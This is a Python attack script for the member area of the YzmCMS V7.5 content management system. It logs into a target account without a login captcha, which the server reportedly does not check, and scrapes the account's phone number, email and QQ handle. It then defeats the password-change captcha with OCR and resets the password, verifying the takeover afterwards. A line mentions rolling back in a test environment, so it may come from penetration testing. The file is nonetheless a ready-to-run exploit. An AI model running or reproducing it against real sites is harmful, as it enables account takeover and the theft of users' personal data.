#!/usr/bin/env python3
# YzmCMS V7.5 会员面后利用：account.html 取 PII + password.html 改密（ddddocr 过码）
# 用法:
#   python3 yzmcms_member_account_pwreset.py --base https://www.target.com \
#          --user <user> --old <oldpass> --new '<newpass>' [--read-only]
# 依赖: pip3 install requests ddddocr
# 判据:
#   读资料成功 = 200 且 title 含「修改资料-用户中心」，正则取到 name="mobile" value="..."
#   改密前置   = 不带 code 提交返回「验证码不正确！」（说明该站改密面真校验验证码）
#   改密成功   = 返回更新成功页，且旧口令登录 status:0、新口令登录 status:1
import argparse, re, sys, time
import requests

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

def new_session():
    s = requests.Session()
    s.headers.update({"User-Agent": UA})
    return s

def login(s, base, user, pw):
    """会员登录：服务端不校验 code（同族 id=642），不带 code 直接提交。"""
    url = f"{base}/member/index/login.html"
    s.get(url, timeout=15)
    r = s.post(url, data={"username": user, "password": pw, "dosubmit": "登 录"},
               headers={"X-Requested-With": "XMLHttpRequest", "Referer": url}, timeout=15)
    try:
        j = r.json()
    except Exception:
        print(f"[login] 非 JSON（可能被 WAF/验证码拦截）: {r.text[:200]}")
        return False
    ok = str(j.get("status")) == "1" or "登录成功" in str(j.get("message", ""))
    print(f"[login] {user}:{pw} -> {j.get('status')} {j.get('message')}")
    return ok

def read_profile(s, base):
    """读个人资料，提取手机号等 PII（只读）。"""
    r = s.get(f"{base}/member/index/account.html", timeout=15)
    html = r.text
    m = re.search(r"<title>\s*(.*?)\s*</title>", html, re.S)
    title = m.group(1) if m else ""
    print(f"[account] {r.status_code} title={title}")
    if r.status_code != 200 or "用户中心" not in title:
        print("[account] 会话可能已失效")
        return {}
    out = {}
    for f in ("username", "mobile", "email", "nickname", "qq"):
        m = re.search(r'name="%s"[^>]*value="([^"]*)"' % f, html)
        if m and m.group(1):
            out[f] = m.group(1)
    print(f"[account] PII: {out}")
    return out

def ocr_code(s, base):
    """取会员验证码图并识别（绑定会话，必须用同一 Session）。"""
    import ddddocr
    r = s.get(f"{base}/api/index/code.html", timeout=15,
              headers={"Referer": f"{base}/member/index/password.html"})
    if r.status_code != 200 or len(r.content) < 200:
        print(f"[ocr] 取码异常 {r.status_code} len={len(r.content)}")
        return None
    code = ddddocr.DdddOcr(show_ad=False).classification(r.content)
    print(f"[ocr] code={code}")
    return code

def change_pw(s, base, old, new, code):
    """返回 True=明确成功 / False=验证码不正确 / None=无法判定"""
    url = f"{base}/member/index/password.html"
    r = s.post(url, data={"oldpass": old, "password": new, "password2": new, "code": code},
               headers={"X-Requested-With": "XMLHttpRequest", "Referer": url}, timeout=15)
    body = r.text
    try:
        j = r.json()
        msg, status = str(j.get("message", "")), j.get("status")
    except Exception:
        status, msg = "html", body[:120].replace("\n", " ")
    print(f"[chpass] status={status} msg={msg}")
    if "验证码不正确" in msg:
        return False
    if str(status) == "1" or ("成功" in body and "验证码" not in body):
        return True
    return None

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--user", required=True)
    ap.add_argument("--old", required=True)
    ap.add_argument("--new")
    ap.add_argument("--read-only", action="store_true")
    ap.add_argument("--tries", type=int, default=5, help="OCR 重试次数")
    a = ap.parse_args()
    base = a.base.rstrip("/")

    s = new_session()
    if not login(s, base, a.user, a.old):
        sys.exit("[abort] 旧口令登录失败，会话拿不到")
    read_profile(s, base)
    if a.read_only or not a.new:
        print("[done] 只读模式，不改密")
        return

    # 前置判定：不带 code 时必须被拒（证明改密面真校验；否则可直接改）
    r = change_pw(s, base, a.old, a.new, code="")
    if r:
        print("[warn] 不带 code 竟然改密成功 —— 该站改密面也未校验验证码，无需 OCR")
        return
    if r is None:
        print("[warn] 不带 code 的响应无法判定，继续按需过码流程")

    changed = False
    for i in range(1, a.tries + 1):
        code = ocr_code(s, base)
        if not code:
            continue
        if change_pw(s, base, a.old, a.new, code=code):
            print(f"[+] 改密成功（第 {i} 次 OCR）")
            changed = True
            break
        time.sleep(0.5)
    if not changed:
        sys.exit("[-] OCR 未过码，放弃（别把 OCR 失败当验证码绕过）")

    # 复核：旧口令失败 + 新口令成功
    old_ok = login(new_session(), base, a.user, a.old)
    new_ok = login(new_session(), base, a.user, a.new)
    print(f"[verify] old_ok={old_ok} new_ok={new_ok}")
    if new_ok and not old_ok:
        print("[!] 改密已生效 —— 测试环境请立即改回原口令")
        print(f"    回滚: python3 {sys.argv[0]} --base {base} --user {a.user} "
              f"--old '{a.new}' --new '{a.old}'")

if __name__ == "__main__":
    main()